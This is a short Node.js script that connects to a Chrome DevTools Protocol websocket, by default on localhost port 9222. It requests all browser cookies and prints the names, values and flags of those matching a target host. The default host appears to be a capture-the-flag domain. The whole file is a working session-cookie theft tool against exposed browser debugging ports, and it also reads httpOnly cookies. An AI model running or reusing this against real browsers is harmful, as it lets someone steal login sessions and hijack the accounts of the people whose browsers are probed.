// Probe a candidate DevTools websocket endpoint and ask for cookies on a host.
const url = process.argv[2] || "ws://127.0.0.1:9222";
const host = process.argv[3] || "nc3ctf.dk";
const ws = new WebSocket(url);
const timer = setTimeout(() => { console.log(JSON.stringify({ url, ok: false, error: "timeout" })); ws.close(); process.exit(0); }, 4000);

ws.addEventListener("open", () => {
  ws.send(JSON.stringify({ id: 1, method: "Storage.getCookies", params: { browserContextId: undefined } }));
});
ws.addEventListener("message", (ev) => {
  clearTimeout(timer);
  try {
    const msg = JSON.parse(ev.data);
    if (msg.id === 1) {
      const cookies = (msg.result?.cookies || []).filter((c) => c.domain.includes(host));
      console.log(JSON.stringify({ url, ok: true, cookies: cookies.map((c) => ({ name: c.name, value: c.value, domain: c.domain, path: c.path, httpOnly: c.httpOnly, secure: c.secure, expires: c.expires })) }));
      ws.close();
      process.exit(0);
    }
  } catch (e) {
    console.log(JSON.stringify({ url, ok: false, error: String(e) }));
    process.exit(0);
  }
});
ws.addEventListener("error", (ev) => {
  clearTimeout(timer);
  console.log(JSON.stringify({ url, ok: false, error: ev.message || "error" }));
  process.exit(0);
});
